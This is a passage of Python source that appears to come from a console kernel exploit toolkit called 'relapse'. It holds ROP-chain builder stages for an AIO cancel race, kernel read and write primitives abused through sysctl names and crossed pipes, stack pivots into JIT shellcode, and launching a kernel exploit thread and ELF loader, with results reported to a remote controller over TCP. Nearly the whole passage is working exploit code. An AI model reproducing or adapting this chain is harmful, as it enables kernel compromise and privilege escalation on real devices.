        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        gid_off = r.place(struct.pack('<I', gid))
        name_off = r.place(name.encode() + b'\x00')
        r.set(cancel_rdi, r.addr(gid_off))
        r.set(na_slot, r.addr(name_off))
        r.set(nw_slot, r.addr(name_off))
        r.set(nr_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    def stage_cancel_and_test(self, group_ids_data, cancel_index, name,
                              test_value=0x41414141):
        print(f'[relapse] Stage: cancel #{cancel_index} + write_test')
        r = self._new_rop()
        self._diag_marker(r, b'S:CANCEL')
        S = self.SCRATCH
        states_buf = S + 0xD00
        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        val_buf = S + 0x1F18
        gid = struct.unpack_from('<I', group_ids_data, cancel_index * 4)[0]
        r.align()
        cancel_rdi = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(states_buf); r.pop_rsi(1)
        r.call_lk('aio_multi_cancel')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(test_value)
        r.pop_rdi(val_buf); r.store()
        r.align()
        r.set_r8(4)
        nw_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0); r.pop_rcx(val_buf)
        r.call_lk('sysctlbyname')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        nr_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rdi(out_buf + 8); r.store()
        buf_slot = r.tcp_send(12)
        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        gid_off = r.place(struct.pack('<I', gid))
        name_off = r.place(name.encode() + b'\x00')
        r.set(cancel_rdi, r.addr(gid_off))
        r.set(na_slot, r.addr(name_off))
        r.set(nw_slot, r.addr(name_off))
        r.set(nr_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    # ── Kernel R/W stages ───────────────────────────────────────────

    def stage_kread_batch(self, addrs):
        """Read up to 16 kernel dwords via the sysctl window.
        All addresses must share the same high 32 bits."""
        print(f'[relapse] Stage: kread_batch ({len(addrs)} addrs)')
        r = self._new_rop()
        self._diag_marker(r, b'S:KREAD_')
        S = self.SCRATCH
        result_buf = S + 0x1E00
        lenp = S + 0x1F10
        name_a_slots = []
        name_b_slots = []
        val_slots = []
        for i, addr in enumerate(addrs):
            lo = addr & 0xFFFFFFFF
            out_off = result_buf + i * 8
            r.align()
            r.set_r8(4)
            na_slot = r.pos() + 8
            r.pop_rdi(0)
            r.pop_rdx(0); r.pop_rsi(0)
            va_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            name_a_slots.append(na_slot)
            val_slots.append((va_slot, lo))
            r.pop_rax(4)
            r.pop_rdi(lenp); r.store()
            r.align()
            nb_slot = r.pos() + 8
            r.pop_rdi(0)
            r.pop_rdx(lenp); r.pop_rsi(out_off)
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            name_b_slots.append(nb_slot)
        buf_slot = r.tcp_send(len(addrs) * 8)
        r.set(buf_slot, result_buf)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        for s in name_a_slots:
            r.set(s, r.addr(name_a_off))
        for s in name_b_slots:
            r.set(s, r.addr(name_b_off))
        for va_slot, lo in val_slots:
            voff = r.place(struct.pack('<I', lo))
            r.set(va_slot, r.addr(voff))
        return r.build(auto_ending=False)

    def stage_kwrite32(self, addr, value):
        print(f'[relapse] Stage: kwrite32(0x{addr:x}, 0x{value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        r.align()
        r.set_r8(4)
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        va_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.align()
        r.set_r8(4)
        nb_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        vw_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        val_lo_off = r.place(struct.pack('<I', addr & 0xFFFFFFFF))
        val_wr_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
        r.set(na_slot, r.addr(name_a_off))
        r.set(nb_slot, r.addr(name_b_off))
        r.set(va_slot, r.addr(val_lo_off))
        r.set(vw_slot, r.addr(val_wr_off))
        return r.build(auto_ending=False)

    def stage_kwrite32_batch(self, writes):
        """Batch multiple kwrite32 operations into one chain.
        writes: list of (addr, value) tuples. All addrs must share
        the same high 32 bits. Max ~8 writes per chain.
        Returns 1B: [0x01]."""
        print(f'[relapse] Stage: kwrite32_batch ({len(writes)} writes)')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        na_slots = []
        nb_slots = []
        va_slots = []
        vw_slots = []
        for _ in writes:
            r.align()
            r.set_r8(4)
            na_slot = r.pos() + 8
            r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
            va_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            na_slots.append(na_slot)
            va_slots.append(va_slot)
            r.align()
            r.set_r8(4)
            nb_slot = r.pos() + 8
            r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
            vw_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            nb_slots.append(nb_slot)
            vw_slots.append(vw_slot)
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        for i, (addr, value) in enumerate(writes):
            val_lo_off = r.place(struct.pack('<I', addr & 0xFFFFFFFF))
            val_wr_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
            r.set(na_slots[i], r.addr(name_a_off))
            r.set(nb_slots[i], r.addr(name_b_off))
            r.set(va_slots[i], r.addr(val_lo_off))
            r.set(vw_slots[i], r.addr(val_wr_off))
        return r.build(auto_ending=False)

    def stage_kwrite32_oidc(self, value):
        """Write through OID C (p1003_1b.priority_scheduling) to change
        OID B's window high."""
        print(f'[relapse] Stage: kwrite32_oidc(0x{value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        r.align()
        r.set_r8(4)
        nc_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        vc_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_c_off = r.place(b'p1003_1b.priority_scheduling\x00')
        val_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
        r.set(nc_slot, r.addr(name_c_off))
        r.set(vc_slot, r.addr(val_off))
        return r.build(auto_ending=False)

    # ── Payload stages ──────────────────────────────────────────────

    def stage_jitshm_create(self, size):
        """Call jitshm_create(name="", size, PROT_RWX) — syscall 0x215.
        Returns 8B: [fd_or_err(8)]. Requires JIT-entitled authid."""
        print(f'[relapse] Stage: jitshm_create ({size} bytes)')
        r = self._new_rop()
        self._diag_marker(r, b'S:JITSHM')
        S = self.SCRATCH
        result = S + 0x1E00
        name_buf = S + 0x1D00

        r.pop_rax(0)
        r.pop_rdi(name_buf); r.store()

        # jitshm_create(name, size, prot) — syscall 0x215
        r.align()
        r.pop_rax(0x215)
        r.pop_rdi(name_buf)
        r.pop_rdx(7)
        r.pop_rsi(size)
        r.pop_rcx(0)
        r.qw(r._lk('clean_syscall'))
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_mmap_fd(self, size, fd, prot=7, flags=1):
        """mmap(0, size, prot, flags, fd, 0). Returns 8B: [addr(8)]."""
        print(f'[relapse] Stage: mmap_fd (size={size}, fd={fd})')
        r = self._new_rop()
        self._diag_marker(r, b'S:MMAP_F')
        S = self.SCRATCH
        result = S + 0x1E00

        r.align()
        r.set_r8(fd)
        r.pop_rdi(0)
        r.pop_rdx(prot)
        r.pop_rsi(size)
        r.pop_rcx(flags)
        r.call_lk('mmap')
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_recv_into(self, dest_addr, size):
        print(f'[relapse] Stage: recv_into(0x{dest_addr:x}, {size})')
        r = self._new_rop()
        self._diag_marker(r, b'S:RECV_I')
        S = self.SCRATCH
        CONN_FD = self.CONN_FD_LOC
        r.align()
        mcpy_dst = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(8)
        r.pop_rsi(CONN_FD)
        r.call_n(r.fw.sn['plt_memcpy'])
        ready_slot = r.tcp_send(4)
        r.set(ready_slot, S + 0x1F00)
        r.align()
        r.set_r8(0)
        r.pop_rax(0x1D)
        recv_fd = r.target()
        r.pop_rdi(0)
        r.pop_rdx(size)
        r.pop_rsi(dest_addr)
        r.pop_rcx(0x40)
        r.qw(r._lk('clean_syscall'))
        r.pop_rdi(S + 0x1F20); r.store()
        r.set(mcpy_dst, r.addr(recv_fd))
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_socket_ipv6_pair(self):
        """Create two AF_INET6 SOCK_DGRAM sockets. Returns 8B: [fd0(4), fd1(4)]."""
        print('[relapse] Stage: socket_ipv6_pair')
        r = self._new_rop()
        self._diag_marker(r, b'S:SOCKET')
        S = self.SCRATCH
        result = S + 0x1F00

        r.align()
        r.pop_rdi(28)         # AF_INET6
        r.pop_rdx(0)          # SOCK_DGRAM
        r.pop_rsi(2)
        r.call_lk('socket')
        r.pop_rdi(result); r.store()

        r.align()
        r.pop_rdi(28)
        r.pop_rdx(0)
        r.pop_rsi(2)
        r.call_lk('socket')
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_setsockopt_ipv6(self, fd0, fd1):
        """Set IPV6_2292PKTOPTIONS on fd0 and IPV6_PKTINFO on fd1.
        Returns 8B: [rv0(4), rv1(4)]."""
        print(f'[relapse] Stage: setsockopt_ipv6 (fd0={fd0}, fd1={fd1})')
        r = self._new_rop()
        self._diag_marker(r, b'S:SETSOC')
        S = self.SCRATCH
        result = S + 0x1F00
        cmsghdr_buf = S + 0x1D00  # 0x18 bytes
        pktinfo_buf = S + 0x1D20  # 0x14 bytes

        # Build cmsghdr: {len=0x14, level=IPPROTO_IPV6(41), type=IPV6_TCLASS(61)}
        r.pop_rax(0x14)
        r.pop_rdi(cmsghdr_buf); r.store()
        r.pop_rax(41)   # IPPROTO_IPV6
        r.pop_rdi(cmsghdr_buf + 4); r.store()
        r.pop_rax(61)   # IPV6_TCLASS
        r.pop_rdi(cmsghdr_buf + 8); r.store()
        r.pop_rax(0)
        r.pop_rdi(cmsghdr_buf + 12); r.store()
        r.pop_rdi(cmsghdr_buf + 16); r.store()
        r.pop_rdi(cmsghdr_buf + 20); r.store()

        # setsockopt(fd0, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsghdr, 0x18)
        r.align()
        r.set_r8(0x18)
        r.pop_rdi(fd0)
        r.pop_rdx(25)   # IPPROTO_IPV6
        r.pop_rsi(41)   # IPV6_2292PKTOPTIONS
        r.pop_rcx(cmsghdr_buf)
        r.call_lk('setsockopt')
        r.pop_rdi(result); r.store()

        # Zero pktinfo buf
        r.pop_rax(0)
        for i in range(0, 0x14, 8):
            r.pop_rdi(pktinfo_buf + i); r.store()

        # setsockopt(fd1, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, 0x14)
        r.align()
        r.set_r8(0x14)
        r.pop_rdi(fd1)
        r.pop_rdx(46)   # IPPROTO_IPV6
        r.pop_rsi(41)   # IPV6_PKTINFO
        r.pop_rcx(pktinfo_buf)
        r.call_lk('setsockopt')
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_create_single_pipe(self):
        """Create one blocking pipe pair. Returns 8B: [rd(4), wr(4)]."""
        print('[relapse] Stage: create_single_pipe')
        r = self._new_rop()
        self._diag_marker(r, b'S:CREATE')
        S = self.SCRATCH
        pipe_buf = S + 0x1D00
        result = S + 0x1F00

        r.align()
        r.pop_rdi(pipe_buf); r.pop_rsi(0)
        r.call_lk('pipe2')

        r.align()
        r.pop_rdi(result); r.pop_rdx(8); r.pop_rsi(pipe_buf)
        r.call_n(r.fw.sn['plt_memcpy'])

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_call_elfldr(self, entry, rw0=0, rw1=0, rwpipe0=0, rwpipe1=0,
                           pipe_f_data=0, kernel_data_base=0, dlsym_addr=0):
        """Build elfldr_args and call entry via pivot. Returns 8B: [rv(4), pad(4)]."""
        print(f'[relapse] Stage: call_elfldr (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:CALL_E')
        LC_POP_RDI = r.fw.lc['pop_rdi']
        LC_PIVOT = r.fw.lc['pivot']
        LC_STORE = r.fw.lc['store']
        S = self.SCRATCH
        result_addr = S + 0x1F00
        PIVOT_FWD = S + 0x1C00
        PIVOT_RET = S + 0x1C40
        NST = S + 0x1B00
        NST = (NST & ~0xF) | 8

        # elfldr_args_t layout:
        #   +0x00: syscall_wrapper (void*)   — getpid from libkernel
        #   +0x08: rwpipe (int*)             — pointer to [rd, wr] on stack
        #   +0x10: rwpair (int*)             — pointer to [fd0, fd1] on stack
        #   +0x18: pipe_f_data (uintptr_t)
        #   +0x20: kernel_data_base (uintptr_t)
        #   +0x28: payloadout (int*)         — pointer to result
        args_buf = S + 0x1D20
        rwpipe_buf = S + 0x1D80  # int[2]
        rwpair_buf = S + 0x1D90  # int[2]
        payloadout = S + 0x1DA0  # int

        # Write rwpipe and rwpair arrays
        r.pop_rax(rwpipe0 | (rwpipe1 << 32))
        r.pop_rdi(rwpipe_buf); r.store()
        r.pop_rax(rw0 | (rw1 << 32))
        r.pop_rdi(rwpair_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(payloadout); r.store()

        # sys_dynlib_dlsym — SDK CRT uses this to resolve all syscall wrappers.
        # If dlsym_addr is provided, use our JIT stub that copies name strings
        # to the stack (bypasses copyin-from-JIT block). Otherwise raw dlsym.
        r.pop_rax(dlsym_addr if dlsym_addr else r._lk('kernel_dlsym'))
        r.pop_rdi(args_buf + 0x00); r.store()
        r.pop_rax(rwpipe_buf)
        r.pop_rdi(args_buf + 0x08); r.store()
        r.pop_rax(rwpair_buf)
        r.pop_rdi(args_buf + 0x10); r.store()
        r.pop_rax(pipe_f_data)
        r.pop_rdi(args_buf + 0x18); r.store()
        r.pop_rax(kernel_data_base)
        r.pop_rdi(args_buf + 0x20); r.store()
        r.pop_rax(payloadout)
        r.pop_rdi(args_buf + 0x28); r.store()

        # Trampoline on SCRATCH stack
        r.pop_rax(args_buf)
        r.pop_rdi(NST + 0x00); r.store()
        r.pop_rax(entry)
        r.pop_rdi(NST + 0x08); r.store()
        r.pop_rax(r._lc(LC_POP_RDI))
        r.pop_rdi(NST + 0x10); r.store()
        r.pop_rax(PIVOT_RET)
        r.pop_rdi(NST + 0x18); r.store()
        r.pop_rax(r._lc(LC_PIVOT))
        r.pop_rdi(NST + 0x20); r.store()

        # Forward pivot frame
        r.pop_rax(NST)
        r.pop_rdi(PIVOT_FWD + 0x38); r.store()

        # Return pivot frame (patched below)
        cont_slot = r.pos() + 8
        r.pop_rax(0)
        r.pop_rdi(PIVOT_RET + 0x38); r.store()

        # Pivot!
        r.align()
        r.pop_rdi(PIVOT_FWD)
        r.pivot()

        # Chain continuation
        chain_cont = r.pos()
        r.qw(result_addr)
        r.qw(r._lc(LC_STORE))

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result_addr)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)

        r.set(cont_slot, r.addr(chain_cont))
        return r.build(auto_ending=False)

    def stage_call_shellcode(self, entry, args_addr, result_offset=0x30,
                              result_size=0x30, stack_top=0):
        """Call a JIT shellcode function: entry(args_addr).
        Uses pivot for clean call/return. Sends result_size bytes from
        args_addr + result_offset after the call completes."""
        print(f'[relapse] Stage: call_shellcode (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:CALL_S')
        LC_POP_RDI = r.fw.lc['pop_rdi']
        LC_PIVOT = r.fw.lc['pivot']
        LC_STORE = r.fw.lc['store']
        S = self.SCRATCH
        result_addr = S + 0x1F00
        PIVOT_FWD = S + 0x1C00
        PIVOT_RET = S + 0x1C40
        NST = (stack_top - 0x100) if stack_top else (S + 0x1B00)
        NST = (NST & ~0xF) | 8

        r.pop_rax(args_addr)
        r.pop_rdi(NST + 0x00); r.store()
        r.pop_rax(entry)
        r.pop_rdi(NST + 0x08); r.store()
        r.pop_rax(r._lc(LC_POP_RDI))
        r.pop_rdi(NST + 0x10); r.store()
        r.pop_rax(PIVOT_RET)
        r.pop_rdi(NST + 0x18); r.store()
        r.pop_rax(r._lc(LC_PIVOT))
        r.pop_rdi(NST + 0x20); r.store()

        r.pop_rax(NST)
        r.pop_rdi(PIVOT_FWD + 0x38); r.store()

        cont_slot = r.pos() + 8
        r.pop_rax(0)
        r.pop_rdi(PIVOT_RET + 0x38); r.store()

        r.align()
        r.pop_rdi(PIVOT_FWD)
        r.pivot()

        chain_cont = r.pos()
        r.qw(result_addr)
        r.qw(r._lc(LC_STORE))

        buf_slot = r.tcp_send(result_size)
        r.set(buf_slot, args_addr + result_offset)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)

        r.set(cont_slot, r.addr(chain_cont))
        return r.build(auto_ending=False)

    def stage_kexp_spawn(self, entry, master_rd, master_wr,
                          victim_rd, victim_wr, allproc_addr,
                          elfldr_addr, elfldr_size):
        """Build kexp_args, call pthread_create to spawn kexp.bin on its own
        thread. Returns 16B: [create_rv(4), pad(4), pthread_handle(8)]."""
        print(f'[relapse] Stage: kexp_spawn (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KEXP_S')
        N_PLT_PTHREAD_CREATE = r.fw.sn['plt_pthread_create']
        S = self.SCRATCH
        args_buf = S + 0x1D20
        pthread_out = S + 0x1E00
        result = S + 0x1F00

        # kexp_args layout (wobkot):
        #   +0x00: master_pipe[0] (int32, rd)
        #   +0x04: master_pipe[1] (int32, wr)
        #   +0x08: victim_pipe[0] (int32, rd)
        #   +0x0c: victim_pipe[1] (int32, wr)
        #   +0x10: allproc         (uint64)
        #   +0x18: elfldr_addr     (uint64)
        #   +0x20: elfldr_size     (uint64)
        r.pop_rax(master_rd | (master_wr << 32))
        r.pop_rdi(args_buf + 0x00); r.store()
        r.pop_rax(victim_rd | (victim_wr << 32))
        r.pop_rdi(args_buf + 0x08); r.store()
        r.pop_rax(allproc_addr)
        r.pop_rdi(args_buf + 0x10); r.store()
        r.pop_rax(elfldr_addr)
        r.pop_rdi(args_buf + 0x18); r.store()
        r.pop_rax(elfldr_size)
        r.pop_rdi(args_buf + 0x20); r.store()

        # Zero pthread_out
        r.pop_rax(0)
        r.pop_rdi(pthread_out); r.store()
        r.pop_rdi(pthread_out + 8); r.store()

        # scePthreadCreate(&pthread_out, NULL, entry, args_buf, NULL)
        r.align()
        r.set_r8(0)
        r.pop_rdi(pthread_out)
        r.pop_rdx(entry)
        r.pop_rsi(0)
        r.pop_rcx(args_buf)
        r.qw(self.N + N_PLT_PTHREAD_CREATE)

        # Save create rv
        r.pop_rdi(result); r.store()

        # Send: create_rv(4) + pad(4) + pthread_handle(8)
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        buf_slot2 = r.tcp_send(8)
        r.set(buf_slot2, pthread_out)

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_pipe_kw32_batch(self, writes, pipe_fds, verify_addr=0):
        """Write multiple (addr, u32_value) pairs via crossed pipe R/W.
        pipe_fds = (master_rd, master_wr, victim_rd, victim_wr).
        If verify_addr is set, reads 8 bytes from it after all writes
        and sends the result back (8B) for verification.
        Otherwise sends a 4-byte zero ack."""
        mrd, mwr, _vrd, vwr = pipe_fds
        print(f'[relapse] Stage: pipe_kw32_batch ({len(writes)} writes)')
        r = self._new_rop()
        self._diag_marker(r, b'S:PKW32B')
        S = self.SCRATCH
        PIPEBUF = S + 0x1A00   # 24 bytes for pipebuf struct
        VALSLOT = S + 0x1A18   # 4 bytes for the write value

        for addr, val in writes:
            # Build pipebuf: {cnt=4, in=0, out=0, size=0x4000, buffer=addr}
            r.pop_rax(4)
            r.pop_rdi(PIPEBUF); r.store()         # cnt = 4
            r.pop_rax(0)
            r.pop_rdi(PIPEBUF + 4); r.store()     # in = 0
            r.pop_rdi(PIPEBUF + 8); r.store()     # out = 0
            r.pop_rax(0x4000)
            r.pop_rdi(PIPEBUF + 12); r.store()    # size = 0x4000
            r.pop_rax(addr & 0xFFFFFFFF)
            r.pop_rdi(PIPEBUF + 16); r.store()    # buffer lo
            r.pop_rax((addr >> 32) & 0xFFFFFFFF)
            r.pop_rdi(PIPEBUF + 20); r.store()    # buffer hi

            # flush: write(master_wr, pipebuf, 24)
            r.align()
            r.set_args(mwr, PIPEBUF, 24)
            r.call_lk('write')

            # flush: read(master_rd, pipebuf, 24)
            r.align()
            r.set_args(mrd, PIPEBUF, 24)
            r.call_lk('read')

            # Store value, write(victim_wr, &value, 4)
            r.pop_rax(val & 0xFFFFFFFF)
            r.pop_rdi(VALSLOT); r.store()
            r.align()
            r.set_args(vwr, VALSLOT, 4)
            r.call_lk('write')

        if verify_addr:
            # Read 8 bytes from verify_addr via pipe
            r.pop_rax(8)
            r.pop_rdi(PIPEBUF); r.store()
            r.pop_rax(0)
            r.pop_rdi(PIPEBUF + 4); r.store()
            r.pop_rdi(PIPEBUF + 8); r.store()
            r.pop_rax(0x4000)
            r.pop_rdi(PIPEBUF + 12); r.store()
            r.pop_rax(verify_addr & 0xFFFFFFFF)
            r.pop_rdi(PIPEBUF + 16); r.store()
            r.pop_rax((verify_addr >> 32) & 0xFFFFFFFF)
            r.pop_rdi(PIPEBUF + 20); r.store()

            vrd = pipe_fds[2]
            r.align()
            r.set_args(mwr, PIPEBUF, 24)
            r.call_lk('write')
            r.align()
            r.set_args(mrd, PIPEBUF, 24)
            r.call_lk('read')
            r.align()
            r.set_args(vrd, VALSLOT, 8)
            r.call_lk('read')

            buf_slot = r.tcp_send(8)
            r.set(buf_slot, VALSLOT)
        else:
            # Just send 4 bytes ack
            r.pop_rax(0)
            r.pop_rdi(VALSLOT); r.store()
            buf_slot = r.tcp_send(4)
            r.set(buf_slot, VALSLOT)

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_kexp_join(self, pthread_handle):
        """Call pthread_join on the kexp thread. Returns 8B: [join_rv(8)]."""
        print(f'[relapse] Stage: kexp_join (handle=0x{pthread_handle:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KEXP_J')
        N_PLT_PTHREAD_JOIN = r.fw.sn['plt_pthread_join']
        S = self.SCRATCH
        ret_buf = S + 0x1E00
        result = S + 0x1F00

        # Zero ret_buf
        r.pop_rax(0)
        r.pop_rdi(ret_buf); r.store()
        r.pop_rdi(ret_buf + 8); r.store()

        # pthread_join(pthread_handle, &ret_buf)
        r.align()
        r.pop_rdi(pthread_handle)
        r.pop_rsi(ret_buf)
        r.qw(self.N + N_PLT_PTHREAD_JOIN)

        # Save join rv
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_diag(self, test_name='ping'):
        print(f'[relapse] Stage: diag ({test_name})')
        r = self._new_rop()
        self._diag_marker(r, b'S:DIAG__')
        S = self.SCRATCH
        result_buf = S + 0x1F00
        r.phase0()
        r.nop()
        diag_msg_slot = r.pos() + 8
        r.pop_rdi(0); r.call_n(r.fw.sn['sendnotif'])
        if test_name == 'ping':
            r.pop_rax(0xDEAD0001)
            r.pop_rdi(result_buf); r.store()
            r.pop_rax(0xCAFE0001)
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'socketpair':
            pair_addr = S + 0x100
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'aio_submit':
            pair_addr = S + 0x100
            req_buf = S + 0x200
            sink_buf = S + 0x300
            id_out = S + 0x400
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rax(0)
            r.pop_rdi(req_buf); r.store()
            r.pop_rax(1)
            r.pop_rdi(req_buf + 0x08); r.store()
            r.pop_rax(sink_buf)
            r.pop_rdi(req_buf + 0x10); r.store()
            r.pop_rax(0)
            r.pop_rdi(req_buf + 0x18); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(req_buf + 0x20); r.store()
            r.align()
            r.pop_rdi(req_buf); r.pop_rdx(3)
            r.pop_rsi(1); r.pop_rcx(id_out)
            r.call_lk('aio_submit_read')
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(id_out)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'aio_poll':
            pair_addr = S + 0x100
            req_buf = S + 0x200
            sink_buf = S + 0x300
            id_out = S + 0x400
            states_buf = S + 0x410
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rax(0)
            r.pop_rdi(req_buf); r.store()
            r.pop_rax(1)
            r.pop_rdi(req_buf + 0x08); r.store()
            r.pop_rax(sink_buf)
            r.pop_rdi(req_buf + 0x10); r.store()
            r.pop_rax(0)
            r.pop_rdi(req_buf + 0x18); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(req_buf + 0x20); r.store()
            r.align()
            r.pop_rdi(req_buf); r.pop_rdx(3)
            r.pop_rsi(1); r.pop_rcx(id_out)
            r.call_lk('aio_submit_read')
            r.sleep(200000)
            r.align()
            r.pop_rdi(id_out); r.pop_rdx(states_buf)
            r.pop_rsi(1)
            r.call_lk('aio_multi_poll')
            r.pop_rdi(states_buf)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(id_out)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'setup_mini':
            n = 2
            for i in range(n):
                self._emit_socketpair_aio(
                    r,
                    pair_addr=S + 0x100 + i * 8,
                    req_buf=S + 0x200,
                    sink_buf=S + 0x300,
                    id_out=S + 0x400 + i * 4)
